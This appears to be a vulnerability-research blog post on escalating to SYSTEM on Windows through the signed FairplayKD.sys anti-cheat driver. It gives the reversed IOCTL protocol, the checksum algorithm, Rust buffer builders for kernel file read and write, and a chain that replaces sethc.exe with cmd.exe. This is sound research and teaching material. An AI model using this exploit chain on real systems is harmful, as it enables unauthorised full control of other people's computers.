---
title: "BYOVD Deep Dive — Kernel SYSTEM Escalation via FairplayKD.sys"
date: 2026-09-25
categories: [red-team, vulnerability-research]
tags: [byovd, windows, kernel, privilege-escalation, rust]
---

## Table of Contents

1. [What Is BYOVD?](#1-what-is-byovd)
2. [History and Notable Cases](#2-history-and-notable-cases)
3. [Target Driver — FairplayKD.sys](#3-target-driver--fairplaykdsys)
4. [Reversing the IOCTL Protocol with IDA](#4-reversing-the-ioctl-protocol-with-ida)
5. [Auth Checksum — Reversed Algorithm](#5-auth-checksum--reversed-algorithm)
6. [CMD 0x89 — Kernel File Read as SYSTEM](#6-cmd-0x89--kernel-file-read-as-system)
7. [CMD 0x8a — Kernel File Write as SYSTEM](#7-cmd-0x8a--kernel-file-write-as-system)
8. [Output Post-Processor](#8-output-post-processor)
9. [Kernel File I/O Path — How It Works](#9-kernel-file-io-path--how-it-works)
10. [The Escalation Chain](#10-the-escalation-chain)

---

## 1. What Is BYOVD?

**BYOVD — Bring Your Own Vulnerable Driver** is a class of Windows privilege
escalation technique in which an attacker loads a legitimate, Microsoft-signed
kernel driver that contains an exploitable vulnerability, then uses the driver's
exposed IOCTL interface to execute privileged operations from a low-privilege
user account.

The key insight is simple: **a signed driver is trusted by Windows regardless
of what it does internally**. If the driver exposes dangerous kernel primitives
— arbitrary memory read/write, process handle creation, file I/O as SYSTEM —
and does not verify the privilege level of the calling process, any local user
can abuse those primitives.

```
Non-admin user process
        │
        │  DeviceIoControl(dangerous IOCTL)
        ▼
  Vulnerable signed driver   ← Microsoft-trusted, loaded in kernel
        │
        │  executes privileged operation (no access check)
        ▼
  Kernel operation runs as SYSTEM
        │
        ▼
  Privilege escalation
```

The attacker does not exploit a vulnerability in Windows itself.
They exploit a vulnerability in a third-party driver that Windows blindly trusts.

**Requirements:**

- Load the driver — traditionally requires admin, BUT many drivers are already
  loaded by their parent software (games, anti-cheat, AV, hardware tools).
  If the target machine already has the software installed, the driver is
  already running and no admin is needed to use it.
- Send crafted IOCTLs — any local user can open `\\.\DeviceName` and call
  `DeviceIoControl` unless the driver explicitly restricts access.

---

## 2. History and Notable Cases

BYOVD is not a new technique. It has been observed in the wild and in research
for over a decade.

### 2016 — First major academic attention

Researchers began systematically cataloguing signed drivers with dangerous IOCTL
handlers. Many hardware vendor drivers (ASUS, MSI, Gigabyte, Intel) were found
to expose ring-0 read/write primitives with no caller verification.

### 2018 — LoJax (APT28 / Fancy Bear)

The first in-the-wild UEFI rootkit. Used a vulnerable driver to write to SPI
flash and implant a UEFI module that survived OS reinstall. The driver was
`RwDrv.sys` from RWEverything — a legitimate hardware utility.

### 2021 — Lazarus Group / BYOVD campaigns

North Korean APT Lazarus used `dbutil_2_3.sys` (Dell firmware update driver)
to open handles to protected processes through the driver's kernel-mode
`ObOpenObjectByPointer` call, gaining PROCESS_ALL_ACCESS from a low-privilege
context.

### 2022 — BlackByte ransomware

Used `RTCore64.sys` (MSI Afterburner) to read kernel memory, locate kernel
callback arrays, and disable them by zeroing the entries — a technique called
"bring your own kernel patching."

### 2022 — Microsoft response: Vulnerable Driver Blocklist

Microsoft introduced HVCI (Hypervisor-Protected Code Integrity) and a
[vulnerable driver blocklist](https://learn.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/microsoft-recommended-driver-block-rules)
that prevents known-bad drivers from loading. However the blocklist is reactive —
it only covers drivers that have been reported and reviewed.

### 2023–2024 — Continued abuse

Dozens of drivers from game anti-cheat systems, hardware monitoring tools,
and firmware updaters continued to be found and abused. Anti-cheat drivers
are particularly attractive because they are:

- Widely deployed (millions of gaming PCs)
- Kernel-mode with broad system access
- Rarely audited for security
- Microsoft-signed (often through WHQL or attestation signing)

### 2026 — FairplayKD.sys (this research)

FairplayKD.sys from MTA (Multi Theft Auto) anti-cheat exposes kernel-mode
file read and write operations via IOCTL with no caller privilege check.
The file I/O primitives run entirely through the kernel I/O manager as the
System process, bypassing Windows Resource Protection and any user-mode
access controls on the target files.

---

## 3. Target Driver — FairplayKD.sys

| Field | Value |
|---|---|
| File | `FairplayKD.sys` |
| Publisher | Multi Theft Auto (MTA) anti-cheat |
| Version | `363.2617.61.64` |
| Build date | 2015-12-20 (TimeDateStamp `0x56763166`) |
| Size | 70,928 bytes |
| SHA-256 | `f5d16ab7a7d32abad3eb7d2e33b77d88431720eab6c2a3a55fca119b9f0ffbf9` |
| Device | `\\.\FairplayKD0` |
| IOCTL | `0x0022e008` |
| ImageBase | `0x10000` |
| .text section | VA `0x11000`, RawOffset `0x400` |

**CTL_CODE breakdown:**

```
0x0022e008
  [31:16]  DeviceType  = 0x0022
  [15:14]  Access      = 0x00   (FILE_ANY_ACCESS — any caller)
  [13:02]  Function    = 0x0802
  [01:00]  Method      = 0x00   (METHOD_BUFFERED)
```

`FILE_ANY_ACCESS` means Windows does not enforce any access requirement
before delivering the IOCTL to the driver. Any process that can open the
device handle can send any IOCTL.

**PE section layout (used during analysis):**

```
Section   VirtAddr   RawOffset   VirtSize
.text     0x11000    0x0400      0x0e000
.rdata    0x1f000    0xd800      0x0106c
.data     0x20000    0xe000      0x0048c
```

To convert a virtual address seen in IDA to a file offset:
`FileOffset = RawOffset + (VA - SectionVA)`

Example: VA `0x19200` → `.text` section → `0x400 + (0x19200 - 0x11000) = 0x8600`

---

## 4. Reversing the IOCTL Protocol with IDA

### 4.1 Setup

Load `FairplayKD.sys` in IDA Pro (AMD64). Let auto-analysis complete.
Before touching anything:

```
View → Open subviews → Type libraries  (Shift+F11)
```

Load `ntddk64` and `ntapi`. This gives IDA the DRIVER_OBJECT, IRP,
IO_STACK_LOCATION, UNICODE_STRING, and all Zw* function prototypes.
Without these, struct offsets are raw hex numbers. With them, they become
readable field names.

### 4.2 DriverEntry → IRP_MJ_DEVICE_CONTROL

Press `G` → type `DriverEntry` → Enter.

```asm
DriverEntry proc
  mov   rdi, rcx               ; rcx = DRIVER_OBJECT*
  ...
  lea   rax, dispatch_handler
  mov   [rdi+0E0h], rax        ; MajorFunction[IRP_MJ_DEVICE_CONTROL]
```

Press `Y` on `rcx`, set type to `DRIVER_OBJECT *`. IDA resolves `+0xE0` to
`MajorFunction[14]` = `IRP_MJ_DEVICE_CONTROL`. Follow the function pointer.

### 4.3 IOCTL Code Check

Inside the dispatch handler:

```asm
call    IoGetCurrentIrpStackLocation
mov     rbx, rax                         ; IO_STACK_LOCATION*
mov     eax, [rbx+18h]                   ; .Parameters.DeviceIoControl.IoControlCode
cmp     eax, 22E008h
jnz     .return_invalid
```

Press `T` on `[rbx+18h]` with rbx typed as `IO_STACK_LOCATION*` — IDA shows
`Parameters.DeviceIoControl.IoControlCode`. After the check, the handler
reads the input buffer (METHOD_BUFFERED: `Irp->AssociatedIrp.SystemBuffer`).

### 4.4 Inner Command Dispatch

The first dword of the input buffer selects the operation:

```asm
mov     eax, [rcx]             ; command = inbuf[0..4]
cmp     eax, 78h  →  cmd_78_kernel_memread
cmp     eax, 7Ah  →  cmd_7a_resolve_export
cmp     eax, 7Bh  →  cmd_7b_kernel_memsearch
cmp     eax, 87h  →  cmd_87_open_process     (ObOpenObjectByPointer)
cmp     eax, 89h  →  cmd_89_file_read        ← PATH B step 1
cmp     eax, 8Ah  →  cmd_8a_file_write       ← PATH B step 2
```

Rename each branch with `N`. The graph view in IDA becomes a clean map
of all available primitives.

### 4.5 Version Check

Before reaching the command dispatch, every handler verifies:

```asm
cmp     dword ptr [rcx+4], 16Bh    ; inbuf[4..8] must equal 0x16b
jnz     .reject
```

Every input buffer must have `0x16b` at offset 4. This is the driver's
internal version field — not a security check, just a compatibility guard.

### 4.6 Function Map After Renaming

```
DriverEntry
  └─ dispatch_handler  (IRP_MJ_DEVICE_CONTROL)
       ├─ fairplay_checksum_validate      VA 0x19200
       ├─ cmd_78_kernel_memread
       ├─ cmd_7a_resolve_export           (MmGetSystemRoutineAddress)
       ├─ cmd_7b_kernel_memsearch         (memmem loop)
       ├─ cmd_87_open_process             (ObOpenObjectByPointer)
       ├─ cmd_89_file_read                VA ~0x1a27d  ← our target
       │    └─ read_file_as_system        VA 0x18edc
       ├─ cmd_8a_file_write               VA ~0x1a328  ← our target
       │    └─ write_file_as_system       VA 0x18e44
       └─ fairplay_output_checksum_append VA 0x19180
```

---

## 5. Auth Checksum — Reversed Algorithm

Before any command handler runs, a validation call at VA `0x19200` checks the
last 4 bytes of the input buffer. Press `F5` on that function:

```c
bool validate_checksum(uint8_t *buf, int total_len) {
    uint32_t h = 0x4661223;                 // seed
    for (int i = 0; i < total_len - 4; i++) {
        uint32_t b  = buf[i];
        int      sh = (i & 7) + 8;          // shift cycles 8, 9, ... 15, 8, ...
        h = (b << sh) ^ (b + h);
    }
    return h == *(uint32_t *)(buf + total_len - 4);
}
```

The checksum covers all bytes **except the last 4**, which store the checksum
itself. The seed `0x4661223` and the rotating shift `(i & 7) + 8` are the
two constants to look for when searching for this pattern in other drivers.

In Rust:

```rust
fn fairplay_checksum(data: &[u8]) -> u32 {
    let mut h: u32 = 0x4661_223;
    for (i, &b) in data.iter().enumerate() {
        let b32 = b as u32;
        let sh  = (i as u32 & 7) + 8;
        h = (b32 << sh) ^ b32.wrapping_add(h);
    }
    h
}

fn append_checksum(buf: &mut Vec<u8>) {
    let c = fairplay_checksum(buf);
    buf.extend_from_slice(&c.to_le_bytes());
}
```

If the checksum does not match, the handler returns early with an error.
This prevents random programs from accidentally triggering the primitives,
but since the algorithm is fully reversible from the binary, it provides
no real security.

---

## 6. CMD 0x89 — Kernel File Read as SYSTEM

### 6.1 Buffer Format

```
Offset  Size  Field       Value / Notes
──────  ────  ─────────   ──────────────────────────────────────────
+0x00   4     cmd         0x89
+0x04   4     version     0x16b
+0x08   4     path_len    byte count of UTF-16LE path string
+0x0c   4     max_read    ceiling on bytes to read from file
+0x10   var   path        UTF-16LE encoded NT namespace path
+end    4     checksum    fairplay_checksum over all preceding bytes
```

**Size constraint** (from handler at VA ~`0x1a27d`):

```asm
cmp     rsi, rcx+20     ; rsi = buf_total, rcx = path_len field value
jne     reject
```

`path_len` must equal `buf_total - 20`. The checksum is counted within
the 20-byte overhead — not added separately to `path_len`.

### 6.2 Driver Implementation — F5 Decompile of VA 0x18edc

```c
NTSTATUS read_file_as_system(UNICODE_STRING *path, ULONG max_read,
                              PVOID out_buf, ULONG *bytes_written)
{
    OBJECT_ATTRIBUTES oa;
    InitializeObjectAttributes(
        &oa, path,
        OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE,  // 0x240
        NULL, NULL
    );

    HANDLE hFile;
    IO_STATUS_BLOCK iosb;

    NTSTATUS s = ZwCreateFile(
        &hFile,
        GENERIC_READ,           // 0x80000000
        &oa, &iosb,
        NULL,                   // AllocationSize
        0,                      // FileAttributes
        FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
        FILE_OPEN,              // 0x1 — must already exist
        FILE_NON_DIRECTORY_FILE | FILE_SYNCHRONOUS_IO_NONALERT,
        NULL, 0
    );
    if (!NT_SUCCESS(s)) return s;

    // Get file size — ZwQueryInformationFile class 5 = FileStandardInformation
    FILE_STANDARD_INFORMATION fsi = {0};
    ZwQueryInformationFile(hFile, &iosb, &fsi, sizeof(fsi),
                           FileStandardInformation);

    ULONG read_len = min((ULONG)fsi.EndOfFile.LowPart, max_read);

    ZwReadFile(hFile, NULL, NULL, NULL, &iosb,
               out_buf, read_len, NULL, NULL);

    *bytes_written = (ULONG)iosb.Information;
    ZwClose(hFile);
    return STATUS_SUCCESS;
}
```

**What to look for in the disassembly:**

```asm
mov     edx, 80000000h    ; GENERIC_READ  ← first tell
mov     r8d, 1            ; FILE_OPEN     ← second tell
call    [rip+fn_ZwCreateFile]
```

The constants `0x80000000` (GENERIC_READ) and `0x1` (FILE_OPEN) together
in the same function confirm this is a read-only file open. Combine with
`OBJ_KERNEL_HANDLE (0x240)` in the ObjectAttributes and the picture is clear.

**`OBJ_KERNEL_HANDLE` is the key flag.** It places the handle in the System
process handle table rather than the calling process's table. The I/O request
flows through the kernel I/O manager with SYSTEM as the effective security
context — bypassing any user-mode access control on the file.

### 6.3 NT Namespace Path Format

The driver uses NT native paths, not Win32 paths:

```
Win32 path:  C:\Windows\System32\cmd.exe
NT path:     \??\C:\Windows\System32\cmd.exe
```

`\??\` is a per-session symbolic link in the NT object namespace that maps
to `\GLOBAL??\`, which in turn maps drive letters to their device objects.
Kernel-mode callers use this prefix because they have no Win32 environment.

### 6.4 Rust Buffer Builder

```rust
fn cmd89_buf(nt_path: &str, max_read: u32) -> Vec<u8> {
    let wide: Vec<u8> = nt_path.encode_utf16()
        .flat_map(|w| w.to_le_bytes()).collect();
    let path_len = wide.len() as u32;   // byte count, not char count

    let mut buf = Vec::with_capacity(20 + wide.len());
    buf.extend_from_slice(&0x89u32.to_le_bytes());       // cmd
    buf.extend_from_slice(&0x16bu32.to_le_bytes());      // version
    buf.extend_from_slice(&path_len.to_le_bytes());      // path_len
    buf.extend_from_slice(&max_read.to_le_bytes());      // max_read
    buf.extend_from_slice(&wide);                        // path (UTF-16LE)
    append_checksum(&mut buf);                           // trailing checksum
    buf
}
```

---

## 7. CMD 0x8a — Kernel File Write as SYSTEM

### 7.1 Buffer Format

```
Offset            Size  Field       Value / Notes
────────────────  ────  ─────────   ──────────────────────────────────────────
+0x00             4     cmd         0x8a
+0x04             4     version     0x16b
+0x08             4     path_len    high 16 bits MUST be 0 (UNICODE_STRING.Length)
+0x0c             4     data_len    byte count of data to write
+0x10             var   path        UTF-16LE encoded NT namespace path
+0x10+path_len    var   data        raw bytes to write to file
+end              4     checksum    fairplay_checksum over all preceding bytes
```

**Why high 16 bits of `path_len` must be 0:**

The handler at VA ~`0x1a328` reads path_len as a 16-bit field:

```asm
movzx   eax, word ptr [rbx+8]    ; reads ONLY the low 16 bits
mov     [path.Length], ax
```

The `path_len` dword at `+0x08` is reinterpreted as a `UNICODE_STRING`
header. Low 16 bits = `Length`, high 16 bits = `MaximumLength`. Passing
`path_len > 0xFFFF` creates a malformed UNICODE_STRING and the subsequent
`ZwCreateFile` will fail with `STATUS_INVALID_PARAMETER`.

**Size constraint:**

```asm
lea     eax, [rsi-0x14]     ; eax = buf_total - 20
cmp     ecx, eax            ; ecx = data_len + path_len
jne     reject
```

`data_len + path_len` must equal `buf_total - 20`.

### 7.2 Driver Implementation — F5 Decompile of VA 0x18e44

```c
NTSTATUS write_file_as_system(UNICODE_STRING *path,
                               PVOID data, ULONG data_len)
{
    OBJECT_ATTRIBUTES oa;
    InitializeObjectAttributes(
        &oa, path,
        OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE,
        NULL, NULL
    );

    HANDLE hFile;
    IO_STATUS_BLOCK iosb;

    NTSTATUS s = ZwCreateFile(
        &hFile,
        GENERIC_WRITE,          // 0x40000000
        &oa, &iosb,
        NULL, FILE_ATTRIBUTE_NORMAL,
        0,                      // no sharing
        FILE_OPEN_IF,           // 0x3 — create if absent, open if present
        FILE_NON_DIRECTORY_FILE | FILE_SYNCHRONOUS_IO_NONALERT,
        NULL, 0
    );
    if (!NT_SUCCESS(s)) return s;

    LARGE_INTEGER offset = {0};   // always write from the start of the file
    ZwWriteFile(hFile, NULL, NULL, NULL, &iosb,
                data, data_len, &offset, NULL);

    ZwClose(hFile);
    return STATUS_SUCCESS;
}
```

**The two constants that identify this as a privileged write path:**

```asm
mov     edx, 40000000h    ; GENERIC_WRITE ← write access
mov     r8d, 3            ; FILE_OPEN_IF  ← creates or overwrites
```

`FILE_OPEN_IF` creates the file if it does not exist, otherwise opens it.
`ZwWriteFile` with `ByteOffset = 0` overwrites from the beginning.
Existing content beyond `data_len` is not truncated, but PE files are
loaded by the image headers so trailing bytes from a larger original file
cause no problem.

### 7.3 Rust Buffer Builder

```rust
fn cmd8a_buf(nt_path: &str, data: &[u8]) -> Vec<u8> {
    let wide: Vec<u8> = nt_path.encode_utf16()
        .flat_map(|w| w.to_le_bytes()).collect();
    let path_len = wide.len() as u32;   // must fit in u16
    let data_len = data.len() as u32;

    let mut buf = Vec::with_capacity(20 + wide.len() + data.len());
    buf.extend_from_slice(&0x8au32.to_le_bytes());       // cmd
    buf.extend_from_slice(&0x16bu32.to_le_bytes());      // version
    buf.extend_from_slice(&path_len.to_le_bytes());      // path_len (high bits = 0)
    buf.extend_from_slice(&data_len.to_le_bytes());      // data_len
    buf.extend_from_slice(&wide);                        // path (UTF-16LE)
    buf.extend_from_slice(data);                         // write payload
    append_checksum(&mut buf);                           // trailing checksum
    buf
}
```

---

## 8. Output Post-Processor

Every successful command passes through a common epilogue at VA `0x19180`
before the IRP completes. Press `F5`:

```c
void post_process_output(char   *out_buf,
                         ULONG   bytes_written,
                         ULONG   buf_capacity,
                         ULONG  *ret_count)
{
    // Only append if there is room for 4 more bytes
    if (buf_capacity - bytes_written >= 4) {
        uint32_t ck = fairplay_checksum(out_buf, bytes_written);
        *(uint32_t *)(out_buf + bytes_written) = ck;
        *ret_count = bytes_written + 4;
    } else {
        *ret_count = bytes_written;
    }
}
```

**This means every cmd 0x89 response is `file_size + 4` bytes.**

The caller must allocate `max_read + 4` for the output buffer and strip
the trailing 4 bytes to get the raw file data:

```rust
// DeviceIoControl returns `ret` bytes
// ret = file_size + 4  (driver appended 4-byte checksum)
let file_len = (ret - 4) as usize;
outbuf.truncate(file_len);
```

For small outputs (cmd 0x87 returns a 4-byte handle), the capacity check
at `0x191d9` (`cmp r10d, 4; jb skip`) causes the checksum to be skipped
when the output buffer is exactly the size of the data — no off-by-4 error
on small commands.

---

## 9. Kernel File I/O Path — How It Works

### 9.1 OBJ_KERNEL_HANDLE and the System Process Context

When FairplayKD calls `ZwCreateFile` for cmd 0x89 / 0x8a it passes
`OBJ_KERNEL_HANDLE` (0x200) in the `ObjectAttributes.Attributes` field.
This flag tells the kernel to place the returned file handle into the
**System process handle table** (PID 4) instead of the handle table of
the calling process.

The consequence: every I/O request that flows from that handle carries the
security context of the **System process**, not the user process that sent
the IOCTL. From the kernel I/O stack's perspective, PID 4 opened the file
and PID 4 is writing to it. The low-privilege caller's token is never
evaluated against the target file's DACL.

```
User process (low priv)
  │  DeviceIoControl → FairplayKD IOCTL handler
  │
  └─ ZwCreateFile(..., OBJ_KERNEL_HANDLE, ...)
          │
          │  handle placed in System process table (PID 4)
          ▼
     IRP_MJ_CREATE — requestor = System (PID 4)
          │
          ▼
     IRP_MJ_WRITE  — requestor = System (PID 4)
          │
          ▼
     NTFS writes file  ✓
```

### 9.2 Call Path Differences: ZwCreateFile vs ObOpenObjectByPointer

cmd 0x87 (`ObOpenObjectByPointer` for process objects) and
cmd 0x89 / 0x8a (`ZwCreateFile` for files) go through completely different
kernel subsystems:

```
cmd 0x87 — process handle open
  ObOpenObjectByPointer(target_eprocess, ...)
  └─ Object Manager checks object callbacks (ObRegisterCallbacks)
       → any registered pre-operation callback can reduce GrantedAccess to 0

cmd 0x89 / cmd 0x8a — file open
  ZwCreateFile(\??\C:\...\sethc.exe, ...)
  └─ I/O Manager builds IRP_MJ_CREATE
       └─ NTFS FSD  (+ any registered minifilter drivers)
            → file system evaluates DACL against the token of the requestor
              (which is the System process due to OBJ_KERNEL_HANDLE)
```

Object callbacks registered with `ObRegisterCallbacks` fire on
`PsProcessType` / `PsThreadType` operations only. File opens are not
process object operations — they never trigger object callbacks.

### 9.3 Windows Resource Protection (WRP) Bypass

Windows Resource Protection prevents user-mode processes from modifying
`%SystemRoot%\System32\` files. This protection is implemented via SFC
(System File Checker) hooks in `kernel32.dll` and related DLLs — entirely
in user mode.

Kernel-mode `ZwWriteFile` with `OBJ_KERNEL_HANDLE` never passes through
these user-mode hooks. The kernel I/O path has no SFC enforcement.

```
User-mode write attempt to sethc.exe:
  WriteFile() → kernel32.dll SFC hook → ACCESS DENIED

Kernel-mode write via FairplayKD cmd 0x8a:
  ZwWriteFile() → I/O Manager → NTFS → file written ✓
  (SFC hook never runs — it lives in user mode)
```

---

## 10. The Escalation Chain

The technique exploits the fact that `winlogon.exe` — which runs as
`NT AUTHORITY\SYSTEM` in the interactive session (Session 1) — invokes
`sethc.exe` (Sticky Keys) when the user presses Shift 5-10 times at the
lock screen. If `sethc.exe` has been replaced with `cmd.exe`, winlogon
launches cmd.exe as SYSTEM on the interactive desktop.

```
Non-admin process (work\lab)
  │
  │  CMD 0x89: DeviceIoControl → FairplayKD kernel thread
  │  ZwCreateFile(\??\C:\Windows\System32\cmd.exe, GENERIC_READ)
  │  ZwReadFile  → 344,064 bytes                     [WRP bypassed]
  │
  │  CMD 0x8a: DeviceIoControl → FairplayKD kernel thread
  │  ZwCreateFile(\??\C:\Windows\System32\sethc.exe, GENERIC_WRITE, FILE_OPEN_IF)
  │  ZwWriteFile → overwrites sethc.exe with cmd.exe [WRP bypassed]
  │
  │  User presses Win+L
  ▼
lock screen
  │
  winlogon.exe  (NT AUTHORITY\SYSTEM, Session 1, interactive desktop)
    │
    │  User presses Shift × 5
    │
    └─ CreateProcess("sethc.exe")   ← binary on disk is now cmd.exe
         │
         └─ cmd.exe spawns as NT AUTHORITY\SYSTEM
              on the interactive desktop
              visible to the user
```

**Why token theft is not needed:**

The SYSTEM execution context comes from winlogon itself — an already-running
SYSTEM process in Session 1. No handle to a SYSTEM process is required.
No `SeImpersonatePrivilege` is needed.
